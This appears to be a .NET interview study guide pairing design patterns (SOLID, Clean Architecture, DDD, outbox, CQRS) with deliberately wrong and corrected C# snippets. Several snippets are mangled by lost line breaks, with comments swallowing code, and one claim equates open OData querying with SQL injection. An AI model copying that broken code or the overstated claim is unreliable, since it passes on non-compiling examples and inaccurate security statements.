| **Idempotent Consumer** | HR Data Exposure Platform — Cross-boundary events | Without idempotency, every at-least-once delivery is exactly-wrong. Inventory decremented twice, payments charged twice.... |
| **Durable Functions / Orchestration** | Video Streaming Platform — FFmpeg transcoding | Without Durable Functions, failure in step 3 means re-running 1 and 2. For 15K videos, re-transcoding is unacceptable.... |
| **Cache-Aside Pattern** | Post Result Dashboard — Redis Cache | Naive invalidation (delete key) = stampede: 50K simultaneous misses hit DB. Fix: lock-based repopulation or staggered TT... |
| **Output Caching / Response Caching** | Post Result Dashboard | Output caching on user-specific data = User A's response served to User B. Security vulnerability.... |
| **RBAC vs Claims vs Policy-Based Authorization** | HR Data Exposure Platform — Approval-based RBAC | RBAC = role explosion: 10 depts × 5 categories = 100 roles. Adding dept means creating 10 new roles.... |
| **OAuth2 + OIDC Flow Selection** | Post Result Dashboard — SPA Authentication | localStorage + any XSS = attacker reads all tokens. In-memory limits theft to page session.... |
| **Managed Identity (Eliminating Secrets)** | Post Result Dashboard + HR Data Exposure Platform | 'Later' never comes. Connection string in source control, CI logs, dev machines. One compromised laptop = all credential... |
| **JWT Validation — The 5 Checks** | Post Result Dashboard + HR Data Exposure Platform | Any JWT from same tenant accepted. Marketing dashboard token works on HR API with write permissions.... |
| **TDD: Red-Green-Refactor** | Post Result Dashboard + HR Data Exposure Platform — TDD throughout | Tests written after code test implementation details. Refactoring breaks 80% of tests even though behavior unchanged.... |
| **Characterization / Approval Tests** | Relevant to Legacy Monolith scenario | 200 passing LLM tests give false confidence. Tests validated the bug, not the feature.... |
| **Integration Tests with Testcontainers** | Post Result Dashboard — EF Core testing | InMemory hides: transaction rollback, concurrency conflicts, computed columns, query translation. Every one is a prod bu... |
| **Async All the Way** | Post Result Dashboard — 50K concurrent | 100 requests each blocking one thread. Pool grows at 1-2/sec. All blocked, requests queue. 200ms → 30s.... |
| **N+1 Query Detection** | Post Result Dashboard — Performance diagnosis | 100 parents × 5 children = 101 queries instead of 2. At 50K concurrent, millions of unnecessary queries.... |
| **ObjectPool / ArrayPool** | Post Result Dashboard — High-concurrency | Leaked rental = worse than no pooling. Rented arrays may be larger than requested.... |
| **Response Compression** | Post Result Dashboard — Performance fix | Compressing small responses, WebSocket frames, already-compressed content wastes CPU. BREACH attack risk with secrets.... |
| **CI/CD Pipeline Design** | All projects — Azure ADO CI/CD | 45-minute pipeline devs bypass = worse than no pipeline. Code ships untested but everyone believes CI/CD is active.... |
| **Feature Flags / Progressive Rollout** | Post Result Dashboard — Exam comparison updates | Without flags: rollback = redeploy (15-30 min). With flags: rollback = config change, instant. But stale flags = tech de... |
| **Strategy Pattern** | Post Result Dashboard — Report generation | Switch grows quarterly. Each case risks breaking others. Merge conflict magnet.... |
| **Decorator Pattern** | Post Result Dashboard + HR Data Exposure Platform | Without decorators, repo is 30% business, 70% cross-cutting. Can't test business without mocking cache, logger, retry.... |
| **Factory Pattern** | HR Data Exposure Platform — Multi-channel notifications | Without factory, 15 lines copy-pasted 8 places. Add channel, miss 2. Unnoticed for months.... |
| **Mediator Pattern (MediatR)** | HR Data Exposure Platform — Domain events | Confusing MediatR with CQRS signals you don't understand either. Real CQRS has different read/write models.... |
| **Structured Logging with Correlation IDs** | Post Result Dashboard — Application Insights | Without correlation IDs, request touching API → Redis → SQL → Bus = 5 unlinked entries. Timestamp grep doesn't work unde... |
| **Health Checks: Readiness vs Liveness** | Post Result Dashboard — App Service auto-scaling | Health checks testing every dependency = hostage to slowest. Redis 5s = health check 5s = LB thinks unhealthy.... |
| **Optimistic Concurrency (RowVersion)** | Post Result Dashboard — Multi-user editing | Lost update: A fixes attendance, B fixes grades 5s later. B's save overwrites A's fix. Silently wrong.... |
| **Distributed Locking (Redis)** | Post Result Dashboard + HR Data Exposure Platform — Background processing at scale | No lock: duplicate publishing. Lock no TTL: crash = lock forever. TTL too short: expires mid-processing, duplicates agai... |
| **ConfigureAwait(false)** | Post Result Dashboard — Shared library code | Without it in library: WPF calls .Result. Await tries to resume on UI thread. UI blocked. Deadlock.... |
| **ValueTask<T>** | Post Result Dashboard — High-performance reads | Double-await: undefined behavior. Task.WhenAll(vt1, vt2) unsafe. Compiles, passes tests, fails intermittently in prod.... |
| **Strangler Fig Pattern** | iPaaS SOAP-to-REST + API Governance Platform | Full rewrite = 6 months zero features, massive regression. Strangler Fig: endpoint 1 on .NET 8 in week 2.... |
| **Branch by Abstraction** | HR Data Exposure Platform — ETL source migration | Without abstraction: replace means changing 15 files. Bug? Roll back 15 changes. With abstraction: one DI change.... |
| **Blue-Green / Canary Deployment** | Post Result Dashboard — Azure App Service | Unmarked slot settings = production points to staging DB. Users write there. Swap back = those writes lost.... |
| **Transient vs Scoped vs Singleton** | Post Result Dashboard + HR Data Exposure Platform | Request A's tracked entities in B's SaveChanges. Data corruption. Only surfaces under concurrent load.... |
| **Captive Dependency Anti-Pattern** | Post Result Dashboard — DI architecture | Fix is NOT making repo Singleton. Fix: IServiceScopeFactory, new scope per operation.... |
| **Keyed / Named Services (.NET 8)** | HR Data Exposure Platform — Multi-channel notifications | Concrete injection bypasses DI testability. Can't substitute fake without changing constructor.... |
| **IHostedService Silent Failure** | HR Data Exposure Platform + Post Result Dashboard | Most dangerous mode: system looks healthy but outbox messages pile up, events never reach consumers. Hours unnoticed.... |
| **Queue-Based Load Leveling** | Post Result Dashboard — Background report generation | Without queue: 1000 × 30s = 30K thread-seconds. Pool has ~100 threads. All blocked. Dashboard GETs queue behind reports.... |
| **Competing Consumers** | HR Data Exposure Platform — Service Bus consumers | Without sessions: 'AllCompleted' grants access before 'StepApproved' updates trail. Incomplete audit.... |
| **API Versioning** | API Governance Platform — 200+ APIs | Without versioning, rename breaks all 50 simultaneously. 30 don't update. Monday: 30 broken integrations.... |
| **Cursor-Based Pagination** | HR Data Exposure Platform — OData with 15K vendors | Offset + inserts = phantom reads and missed records. In HR, missing employees from compliance query = audit failure.... |
| **Idempotency Keys for POST** | HR Data Exposure Platform — Approval submission | Without: every retry creates new record. TTL too short: retry after expiry goes through. Too long: Redis grows.... |
| **ETag for Conditional Requests** | Post Result Dashboard — 50K concurrent | ETag computation must be cheaper than serialization. Efficient: use DB version, not content hash.... |
| **Span<T> and Memory<T>** | Post Result Dashboard — JSON parsing, high-concurrency | byte[] substring: O(n) allocation+copy. Span.Slice: O(1), zero alloc. At 50K × 10KB = 500MB garbage vs near-zero.... |
| **Closure Memory Leaks** | Post Result Dashboard — Memory dump analysis (from resume) | Lambda using 'x' and another using 'y' in same method = both captured. Long-lived ref to either keeps both alive.... |
| **System.Text.Json vs Newtonsoft** | Post Result Dashboard — API serialization | Newtonsoft handles circular refs (STJ throws). Newtonsoft deserializes to private setters (STJ doesn't). Comments break ... |
| **GC Generations and LOH** | Post Result Dashboard — 50K concurrent | LOH not compacted: different-sized allocs = fragmentation. Memory grows despite 'enough' free space.... |
| **SignalR Scaling with Backplane** | Post Result Dashboard + iCafe (SignalR in boilerplate) | Without backplane, scaling breaks real-time silently. 2 of 3 users don't get updates. Undetectable in single-instance te... |
| **SSE vs WebSocket vs Long Polling** | Video Streaming Platform + Post Result Dashboard | WebSocket behind non-supporting proxy = failure. Without fallback, feature broken for corporate users.... |
| **Store Events, Not State** | HR Data Exposure Platform — Compliance (Wolters Kluwer framing) | Without ES, 'state at 2:15 PM March 3rd?' needs DB snapshots (expensive). With ES, replay to timestamp.... |
| **Event Store + Projections** | HR Data Exposure Platform — Audit and compliance | Rebuild time: 100M events takes hours without snapshots. Snapshots = periodic checkpoints.... |
| **Event Versioning / Schema Evolution** | Relevant to Wolters Kluwer and DDD systems | Mandatory new field breaks all replay. Projection requires field old events don't have. Without upcasters, can't rebuild... |

**Principles & Patterns**

Interview Reference Guide

.NET Lead Developer & LLD Architect

*Every pattern: concept + scenario + project + code (wrong vs right)*


# **HOW TO USE THIS DOCUMENT**

Each entry follows a strict structure designed for lead-level interview prep:

**CONCEPT: **What it is in 2-3 lines. The production-relevant core, not a textbook definition.

**SCENARIO: **A lead-level question. Always 'X breaks, what do you do?' — never 'define X.'

**YOUR PROJECT + WHY: **Which resume project uses this pattern and why it was the right choice there.

**CODE (WRONG vs RIGHT): **Two-column C# examples. The left column is the mistake; the right column is the fix.

**WHAT BREAKS: **The failure mode — what separates lead answers from mid-level.

Drill method: Cover the SCENARIO, write your answer in 5 minutes, then check. The gap = your weak spot.


# **COVERAGE: 73 PATTERNS ACROSS 20 CATEGORIES**

Categories: SOLID PRINCIPLES, ARCHITECTURE PATTERNS, DOMAIN-DRIVEN DESIGN PATTERNS, DATA & PERSISTENCE PATTERNS, RESILIENCE & MESSAGING PATTERNS, CACHING PATTERNS, SECURITY PATTERNS, TESTING PATTERNS, PERFORMANCE PATTERNS, CI/CD & DELIVERY PATTERNS, DESIGN PATTERNS (GoF) IN PRACTICE, OBSERVABILITY & DIAGNOSTICS, CONCURRENCY & THREAD SAFETY, MIGRATION & MODERNIZATION, DI LIFECYCLE MANAGEMENT, BACKGROUND PROCESSING, API DESIGN PATTERNS, .NET INTERNALS, REAL-TIME COMMUNICATION, EVENT SOURCING (WOLTERS KLUWER).



# **SOLID PRINCIPLES**

## **1. Single Responsibility Principle (SRP)**

**CONCEPT: **A class has one reason to change. Not 'one thing' — one axis of change. If business rules and persistence live in same class, a DB change forces business logic changes.

**SCENARIO: ***Your OrderService validates, saves to DB, sends emails, publishes events. A junior says 'it only handles orders so SRP is fine.' How do you refactor?*

**YOUR PROJECT: **Post Result Dashboard — Clean Architecture

**WHY HERE: **Strict layer separation exists because of SRP. Domain owns comparison logic. Infrastructure owns persistence. Report generation leaking into domain means every Redis change forces domain recompilation.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
public class OrderService {
    public void PlaceOrder(Order order)
    {
        if (order.Total <= 0)
        throw new Exception("Invalid");
        _dbContext.Orders.Add(order);
        _dbContext.SaveChanges();
        _smtpClient.Send(BuildEmail(order));
        _serviceBus.Publish(
        new OrderPlaced());
    }
    // 4 reasons to change in 1 class
}
```

**✓ RIGHT**
```csharp
public class OrderValidator
: IValidator<Order> { ... }
public class OrderRepository
: IOrderRepository { ... }
public class OrderNotifier
: IOrderNotifier { ... }
public class PlaceOrderHandler {
    public void Handle(PlaceOrderCmd c)
    {
        _validator.Validate(c.Order);
        _repo.Save(c.Order);
        _notifier.Notify(c.Order);
    }
    // Orchestrates, owns nothing
}
```

**WHAT BREAKS WITHOUT IT: **Without SRP, a report PDF format change forces redeployment of the comparison engine. At 50K concurrent, redeploying for a PDF tweak = unnecessary downtime risk.


## **2. Open/Closed Principle (OCP)**

**CONCEPT: **Open for extension, closed for modification. New behavior via new classes, not editing switch/if chains. Strategy pattern, polymorphism, DI.

**SCENARIO: ***Report generation supports PDF. Product wants Excel/CSV. Code has if(format == 'pdf') in 12 files. How to refactor so next format needs zero existing code changes?*

**YOUR PROJECT: **Post Result Dashboard — Report Generation

**WHY HERE: **Each report format is a new IReportGenerator implementation registered in DI, not another branch in existing code.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
public byte[] Generate(string fmt) {
    if (fmt == "pdf")
    return GenPdf(data);
    else if (fmt == "excel")
    return GenExcel(data);
    else if (fmt == "csv")
    return GenCsv(data);
    // Adding HTML? Edit THIS file.
    // Risk breaking PDF logic.
}
```

**✓ RIGHT**
```csharp
public interface IReportGenerator {
    string Format { get;
    }
    byte[] Generate(ReportData data);
}
public class PdfReport
: IReportGenerator { ... }
public class ExcelReport
: IReportGenerator { ... }
// Adding HTML? New class + DI reg. // Zero changes to existing code. services.AddKeyedScoped
<IReportGenerator,HtmlReport>("html");
```

**WHAT BREAKS WITHOUT IT: **Adding HTML export means touching 12 files. Every format change risks breaking PDF. Merge conflict factory.


## **3. Liskov Substitution Principle (LSP)**

**CONCEPT: **Subtypes substitutable for base types without breaking callers. NotImplementedException = LSP violation.

**SCENARIO: ***IRepository<T> has Add, Update, Delete. ReadOnlyAuditRepo throws on Add/Delete. Junior says 'it compiles.' Problem?*

**YOUR PROJECT: **HR Data Exposure Platform — Repositories

**WHY HERE: **Approval system had read-only and read-write repos. ReadOnlyRepo extending full IRepository would blow up at runtime in generic code.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
public class ReadOnlyRepo<T>
: IRepository<T> {
    public T GetById(int id) => ...;
    public void Add(T entity)
    {
        throw new NotSupportedException();
        // Compiles. Explodes at runtime.
    }
    public void Delete(T entity)
    {
        throw new NotSupportedException();
    }
}
```

**✓ RIGHT**
```csharp
public interface IReadRepository<T> {
    T GetById(int id);
    IEnumerable<T> GetAll();
}
public interface IWriteRepository<T>
: IReadRepository<T> {
    void Add(T entity);
    void Delete(T entity);
}
public class AuditRepo<T>
: IReadRepository<T> { ... }
// No dead methods. No exceptions.
```

**WHAT BREAKS WITHOUT IT: **Runtime exceptions when generic service calls IRepository<T>.Add(). Only surfaces in specific workflow paths — passes happy-path tests.


## **4. Interface Segregation Principle (ISP)**

**CONCEPT: **Clients should not depend on methods they don't use. Fat interfaces force unused dependencies.

**SCENARIO: ***INotificationService has Email, SMS, Push, Slack. Billing only sends email. Add SendTeams — what breaks?*

**YOUR PROJECT: **Configurable HR Data Exposure Platform

**WHY HERE: **Different notification needs per bounded context. Fat INotificationService forces every consumer to depend on Slack SDKs they never use.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
public interface INotificationService {
    void SendEmail(string to, string b);
    void SendSMS(string phone, string m);
    void SendPush(string tok, string m);
    void SendSlack(string ch, string m);
    void SendTeams(string ch, string m);
    // Every new channel = every
    // consumer recompiles
}
```

**✓ RIGHT**
```csharp
public interface IEmailSender {
    Task SendAsync(EmailMessage msg);
}
public interface ISlackSender {
    Task SendAsync(SlackMessage msg);
}
// Billing depends only on IEmailSender // Adding ITeamsSender doesn't touch // billing at all.
```

**WHAT BREAKS WITHOUT IT: **Adding Teams forces recompilation of every service referencing the fat interface, even email-only services.


## **5. Dependency Inversion Principle (DIP)**

**CONCEPT: **High-level modules depend on abstractions. Domain defines interfaces; infrastructure implements. Dependency arrows point inward.

**SCENARIO: ***Junior puts 'using EntityFrameworkCore' in Domain project. Why does this get worse over time?*

**YOUR PROJECT: **Post Result Dashboard — Clean Architecture layers

**WHY HERE: **Domain defines IExamResultRepository. Infrastructure implements with EF Core. Domain referencing EF means switching to Cosmos DB requires domain changes.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
// Domain project using Microsoft.EntityFrameworkCore; public class OrderService {
    private readonly AppDbContext _ctx;
    public Order GetOrder(int id)
    {
        return _ctx.Orders
        .Include(o => o.Lines)
        .AsNoTracking()
        .FirstOrDefault(o => o.Id == id);
    }
}
```

**✓ RIGHT**
```csharp
// Domain project — no EF references public interface IOrderRepository {
    Order GetById(int id);
}
// Infrastructure project using Microsoft.EntityFrameworkCore; public class EfOrderRepository
: IOrderRepository {
    public Order GetById(int id)
    => _ctx.Orders.Include(o => o.Lines)
    .AsNoTracking()
    .FirstOrDefault(o => o.Id == id);
}
```

**WHAT BREAKS WITHOUT IT: **EF Core 6→8 upgrade touches business rule code. Blast radius is wrong.


# **ARCHITECTURE PATTERNS**

## **1. Clean Architecture**

**CONCEPT: **Concentric layers, dependency arrows inward. Domain (entities, interfaces). Application (use cases). Infrastructure (EF, Azure). Presentation (controllers).

**SCENARIO: ***Dev argues Clean Architecture is over-engineering for CRUD with 10 endpoints. Are they right? Concrete criteria?*

**YOUR PROJECT: **Post Result Dashboard

**WHY HERE: **Volatile business rules, long lifetime (2024-2026+), team needing clear boundaries. Domain logic changed independently of infrastructure.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
public class ExamController {
    private readonly AppDbContext _ctx;
    public IActionResult Compare(int id)
    {
        var exam = _ctx.Exams.Find(id);
        var score = exam.Marks / exam.Total;
        _ctx.SaveChanges();
        return Ok(score);
    }
    // Business logic in controller.
    // DB access in controller.
    // Everything coupled.
```

**✓ RIGHT**
```csharp
// Domain layer (no dependencies) public class Exam {
    public decimal CalculateScore()
    => Marks / Total;
}
// Application layer public class CompareHandler
: IRequestHandler<CompareCmd> {
    private readonly IExamRepo _repo;
}
// Infrastructure: implements IExamRepo // Controller: calls MediatR only
```

**WHAT BREAKS WITHOUT IT: **Without it, Redis caching change risks breaking exam comparison logic. Can't redeploy entire system for a caching policy change at 50K concurrent.


## **2. API Gateway Pattern (APIM)**

**CONCEPT: **Single entry point for cross-cutting: rate limiting, auth, transformation. Business logic stays in backend services.

**SCENARIO: ***Dev puts business validation (subscription check) in APIM policy. Why dangerous?*

**YOUR PROJECT: **API Governance Platform + HR Data Exposure Platform

**WHY HERE: **200+ APIs through APIM with rate limiting, JWT validation, Liquid templates. APIM enforced policies so each team didn't reinvent auth.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
<!-- Business logic in APIM XML --> <inbound>
<validate-jwt ... />
<rate-limit calls="100" />
<!-- 50 lines of C# in XML! -->
<send-request>
<set-url>@("/check-sub")</set-url>
</send-request>
<!-- Untestable. No breakpoints. --> </inbound>
```

**✓ RIGHT**
```csharp
<!-- APIM: cross-cutting only --> <inbound>
<validate-jwt ... />
<rate-limit calls="100" /> </inbound>
// Business logic in API [Authorize] public class OrderController {
    [HttpPost]
    public async Task<IActionResult>
    Place(PlaceOrderCmd cmd) {
        // Testable, debuggable,
        // visible in App Insights
    }
}
```

**WHAT BREAKS WITHOUT IT: **Business logic in APIM: untestable, invisible to monitoring, shadow codebase only infra team understands.


## **3. OData for Configurable Querying**

**CONCEPT: **Standardized query language ($filter, $select, $expand). Clients build queries without backend changes. Dangerous unrestricted.

**SCENARIO: ***Client sends $expand 6 levels deep creating massive JOIN. What happens to your database?*

**YOUR PROJECT: **HR Data Exposure Platform

**WHY HERE: **15,000 vendors needed configurable HR data access. OData let them build queries without custom endpoints for each use case.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
[EnableQuery] // WIDE OPEN public IQueryable<Employee> Get() {
    return _ctx.Employees;
}
// Client sends: // ?$expand=Manager( //
$expand=DirectReports( //
$expand=Manager)) // = 6-level JOIN, table lock
```

**✓ RIGHT**
```csharp
[EnableQuery(
MaxExpansionDepth = 2,
AllowedQueryOptions =
AllowedQueryOptions.Filter |
AllowedQueryOptions.Select |
AllowedQueryOptions.Top,
PageSize = 100)] public IQueryable<Employee> Get()
=> _ctx.Employees
.Where(e => e.IsActive); // Depth capped, pagination forced
```

**WHAT BREAKS WITHOUT IT: **Unrestricted OData = SQL injection via query composition. One vendor query can bring down DB for all 15,000.


## **4. Microservices vs Modular Monolith**

**CONCEPT: **Microservices: independent deploy, separate data. Modular monolith: single deploy, strict module boundaries. Same independence without distributed complexity.

**SCENARIO: ***4 devs, 3 bounded contexts, 2-year timeline. Lead wants microservices 'for scale.' Counter-argument?*

**YOUR PROJECT: **HR Data Exposure Platform — Bounded Contexts

**WHY HERE: **Deployed as single unit with explicit bounded contexts. 4 devs managing 3 microservices would spend more time on infra than features.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
// 3 microservices, 4 devs // vendor-service (1 dev) // approval-service (1 dev) // compliance-service (1 dev) // infra + DevOps (1 dev) // Result: 75% time on //
service discovery, tracing, //
broker ops, network debugging // 25% time on features
```

**✓ RIGHT**
```csharp
// Modular monolith, 4 devs src/Modules/
Vendor/
(own DbContext)
Approval/
(own DbContext)
Compliance/ (own DbContext) SharedKernel/ (domain events) // Same process, strict boundaries. // Split to microservices WHEN // you need independent scaling. // All 4 devs build features.
```

**WHAT BREAKS WITHOUT IT: **Premature microservices = distributed monolith. All the latency and failure handling, none of the scalability benefits.


# **DOMAIN-DRIVEN DESIGN PATTERNS**

## **1. Aggregate & Aggregate Root**

**CONCEPT: **Cluster of entities treated as single unit for data changes. Root is only entry point. All invariants enforced through root.

**SCENARIO: ***Dev fetches OrderLine directly, changes quantity without going through Order. What invariant breaks?*

**YOUR PROJECT: **HR Data Exposure Platform — DDD modeling

**WHY HERE: **ApprovalRequest (root) with ApprovalSteps. Direct step approval bypasses 'all steps must be approved before access granted.'

**CODE COMPARISON:**

**✗ WRONG**
```csharp
var step = await _ctx.ApprovalSteps
.FirstAsync(s => s.Id == stepId); step.Status = Approved; await _ctx.SaveChangesAsync(); // Invariant broken: 3-step // approval bypassed by approving // one step directly. Vendor gets // access with 1 of 3 approvals.
```

**✓ RIGHT**
```csharp
var request = await _approvalRepo
.GetByIdAsync(requestId); request.ApproveStep(stepId, approver); // Inside ApproveStep: //
validates step order //
checks approver authority //
if all done, grants access await _approvalRepo
.SaveAsync(request);
```

**WHAT BREAKS WITHOUT IT: **Direct access bypasses business rules. In HR, this means unauthorized data exposure. Fix: no repo for ApprovalStep.


## **2. Bounded Context**

**CONCEPT: **Boundary where domain model has specific meaning. Same concept, different models. Communicate via integration events, not shared DB.

**SCENARIO: ***Vendor and Compliance both need employee data. Dev creates shared Employee table. What breaks in 6 months?*

**YOUR PROJECT: **HR Data Exposure Platform — Vendor, Approval, Compliance

**WHY HERE: **Vendor needed name/dept; Compliance needed cert status/audit trail. Shared model polluted with irrelevant fields.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
public class Employee // shared {
    public string Name { get; set;
    }
    public string Dept { get; set;
    }
    // Vendor needs these ^
    public DateTime LastAudit { get; set;}
    public string CertStatus { get; set;}
    // Compliance needs these ^
    // Both teams edit this class.
    // Migration conflicts guaranteed.
```

**✓ RIGHT**
```csharp
// Vendor context namespace Vendor.Domain; public class VendorEmployee {
    public string Name { get; set;
    }
    public string Dept { get; set;
    }
}
// Compliance context namespace Compliance.Domain; public class AuditableEmployee {
    public DateTime LastAudit { get; set;}
    public string CertStatus { get; set;}
}
// Synced via domain events.
```

**WHAT BREAKS WITHOUT IT: **Compliance adds mandatory 'LastAuditDate', Vendor migrations break. Both teams coordinate deployments around shared schema.


## **3. Domain Events (In-Process vs Cross-Boundary)**

**CONCEPT: **In-process (MediatR): same transaction, same BC. Cross-boundary (broker): different transactions, different BCs. Eventually consistent.

**SCENARIO: ***OrderPlaced needs to update read model (same context) AND notify Inventory (different context). Dev publishes both via Service Bus. What's wrong?*

**YOUR PROJECT: **HR Data Exposure Platform + Material & Customer Backend

**WHY HERE: **In-process for read model update (immediate). Cross-boundary via Service Bus for Compliance (eventually consistent).

**CODE COMPARISON:**

**✗ WRONG**
```csharp
await _repo.SaveAsync(order); // Same context — why broker? await _bus.Publish(
new UpdateReadModel(order)); // Different context — correct await _bus.Publish(
new NotifyInventory(order)); // User refreshes, read model // hasn't caught up. Stale data.
```

**✓ RIGHT**
```csharp
await _repo.SaveAsync(order); // Same context: in-process await _mediator.Publish(
new ReadModelUpdate(order)); // Immediate. Same transaction.
// Cross-boundary: via broker await _bus.Publish(
new OrderPlacedEvent(order.Id)); // Eventually consistent (expected).
```

**WHAT BREAKS WITHOUT IT: **Read model via broker = eventually consistent within own context. User approves, refreshes, sees old status. Within same context, that's a bug.


## **4. Repository Pattern**

**CONCEPT: **Abstraction over data access. Returns domain objects. Defined in domain, implemented in infrastructure.

**SCENARIO: ***Dev's repository returns IQueryable<Order>. How does this leak infrastructure into domain?*

**YOUR PROJECT: **Post Result Dashboard + HR Data Exposure Platform

**WHY HERE: **Interfaces in Domain returning domain objects. Infrastructure with EF Core. Domain unit testable with fakes.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
public interface IOrderRepo {
    IQueryable<Order> GetAll();
}
// Caller in Application layer: var orders = _repo.GetAll()
.Include(o => o.Lines) // EF!
.AsNoTracking()
// EF!
.Where(o => o.Active)
.ToListAsync();
```

**✓ RIGHT**
```csharp
public interface IOrderRepo {
    Task<IReadOnlyList<Order>>
    GetActiveAsync();
    Task<Order?> GetByIdAsync(
    OrderId id);
}
// EF details in Infrastructure. // Domain is DB-agnostic.
```

**WHAT BREAKS WITHOUT IT: **IQueryable lets callers chain .Include(), .AsNoTracking(). Domain depends on EF Core LINQ translation. Swap to Cosmos = domain breaks.


## **5. Value Objects**

**CONCEPT: **Immutable, defined by attributes not identity. Encapsulate validation — invalid Email cannot exist.

**SCENARIO: ***Email validated in controller, service, and repo. How does Value Object fix this?*

**YOUR PROJECT: **HR Data Exposure Platform — Domain modeling

**WHY HERE: **ApprovalLevel wrapping int enforcing 1-3 range. Domain cannot contain invalid approval level. One validation point.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
public class Order {
    public string CustomerEmail { get; set;
    }
    public decimal Amount { get; set;
    }
    public string Currency { get; set;
    }
}
// Validation scattered in // controller, service, repo. // Rule changes? Update 3 places.
```

**✓ RIGHT**
```csharp
public record Email {
    public string Value { get;
    }
    public Email(string value) {
        if (!IsValid(value))
        throw new DomainException(
        $"Invalid: {value}");
        Value = value;
    }
}
public record Money(
decimal Amount, Currency Currency); public class Order {
    public Email CustomerEmail { get;
    }
    public Money Total { get;
    }
    // Invalid state impossible.
}
```

**WHAT BREAKS WITHOUT IT: **Without VOs, 'email is valid' in 5 places. Rule changes, 3 updated. 2 missed silently reject valid emails.


## **6. Anti-Corruption Layer (ACL)**

**CONCEPT: **Translation layer between your context and external systems. Prevents external model leaking into domain.

**SCENARIO: ***Consume HR data from Workday, LinkedIn, CSOD. Dev maps all three directly to domain entity. Long-term cost?*

**YOUR PROJECT: **HR Data Exposure Platform — ETL

**WHY HERE: **ACL translated each source's model to canonical Employee. Workday API version change = only Workday adapter changes.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
public class EmployeeService {
    public Employee Sync() {
        var wd = _workdayApi.Get();
        return new Employee {
            Name = wd.EmployeeName,
            // Workday renames this field?
            // YOUR code breaks.
        };
    }
}
```

**✓ RIGHT**
```csharp
public class WorkdayAdapter
: IHRDataSource {
    public CanonicalEmployee Map(
    WorkdayEmployee wd) {
        return new CanonicalEmployee {
            Name = wd.FullName,
            SourceId = wd.WorkdayId
        };
    }
}
// Workday changes? Only this // adapter changes. Domain untouched.
```

**WHAT BREAKS WITHOUT IT: **Without ACL, Workday field rename cascades through domain, service layer, API contracts. Every external system's instability = your domain's instability.


# **DATA & PERSISTENCE PATTERNS**

## **1. Unit of Work (EF Core SaveChangesAsync)**

**CONCEPT: **Groups multiple operations into single transaction. EF Core DbContext IS the Unit of Work. Pipeline: Change Tracker → interceptors → connection lease → SQL batch → implicit transaction → commit → return connection.

**SCENARIO: ***Dev calls SaveChangesAsync after every entity update in a loop (100 iterations). Performance impact?*

**YOUR PROJECT: **Post Result Dashboard — EF Core with Clean Architecture

**WHY HERE: **Exam result comparisons involved updating multiple entities. One SaveChanges batches all updates into one transaction with one connection lease.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
foreach (var order in orders) {
    order.Status = Status.Processed;
    await _ctx.SaveChangesAsync();
    // 100 iterations =
    //
    100 connection leases
    //
    100 transactions
    //
    100 round-trips
    // Pool exhaustion at scale.
}
```

**✓ RIGHT**
```csharp
foreach (var order in orders) {
    order.Status = Status.Processed;
    // Change Tracker tracks it } await _ctx.SaveChangesAsync(); // ONE call: //
1 connection lease //
1 transaction //
1 batched round-trip //
Pool stays healthy.
```

**WHAT BREAKS WITHOUT IT: **100 SaveChanges = 100 connection leases. Under 50K concurrent, default pool of 100 exhausts. TimeoutException, not SqlException.


## **2. CQRS (Command Query Responsibility Segregation)**

**CONCEPT: **Separate models for reads and writes. Write model enforces business rules. Read model optimized for queries (denormalized, cached).

**SCENARIO: ***Customer places order, hits 'My Orders', sees nothing (3-second lag). How handle at API, UX, and infra level?*

**YOUR PROJECT: **Post Result Dashboard — Comparison reports

**WHY HERE: **Writes had complex business rules. Reads needed fast denormalized data. Separating let read side use AsNoTracking, cached projections, Redis.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
public class OrderService {
    public Order GetOrder(int id)
    {
        // Full domain model loaded
        // Change Tracker active
        // Navigation props loaded
        return _ctx.Orders
        .Include(o => o.Lines)
        .First(o => o.Id == id);
    }
    // Same model for reads and writes.
    // Read path pays write overhead.
}
```

**✓ RIGHT**
```csharp
// Write side: domain model public class PlaceOrderHandler {
    public void Handle(PlaceOrderCmd c)
    {
        var order = Order.Create(c);
        _writeRepo.Save(order);
    }
}
// Read side: thin projection public class GetOrderHandler {
    public OrderView Handle(GetOrderQ q)
    => _readDb.QueryAsync<OrderView>(
    "SELECT ... FROM OrderView
    WHERE Id=@id", new{id=q.Id});
}
// No Change Tracker, no domain.
```

**WHAT BREAKS WITHOUT IT: **Without CQRS in high-read system, every read goes through full domain model with Change Tracker overhead.


## **3. Outbox Pattern**

**CONCEPT: **Business state change and outbox message in SAME transaction. Background poller publishes. Separate transactions = log, not outbox.

**SCENARIO: ***Order placed. Inventory, Billing, Notifications must react. Billing fails. What state is the system in?*

**YOUR PROJECT: **HR Data Exposure Platform + Material & Customer Backend

**WHY HERE: **Approval state change and event message in same transaction. Otherwise crash between transactions = access granted but Compliance never knows.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
// BROKEN: Two separate transactions await _ctx.SaveChangesAsync(); // ^ TXN 1 committed
// App crashes HERE = order saved // but no event published. Ever.
await _outboxCtx.Messages.AddAsync(
new OutboxMessage("OrderPlaced")); await _outboxCtx.SaveChangesAsync(); // ^ TXN 2 — may never execute
```

**✓ RIGHT**
```csharp
using var txn = await
_ctx.Database.BeginTransactionAsync();
_ctx.Orders.Add(order); _ctx.OutboxMessages.Add(
new OutboxMessage("OrderPlaced",
JsonSerializer.Serialize(evt)));
await _ctx.SaveChangesAsync(); await txn.CommitAsync(); // Both or neither. Atomic.
```

**WHAT BREAKS WITHOUT IT: **Separate transactions: approval committed but no event published. Audit failure.


## **4. Change Tracker Awareness**

**CONCEPT: **EF Core tracks every entity loaded. Each tracked entity = memory + CPU on SaveChanges. AsNoTracking eliminates for reads.

**SCENARIO: ***Batch job loads 50K records, updates flag on each, calls SaveChanges. Memory spikes to 2GB. Why?*

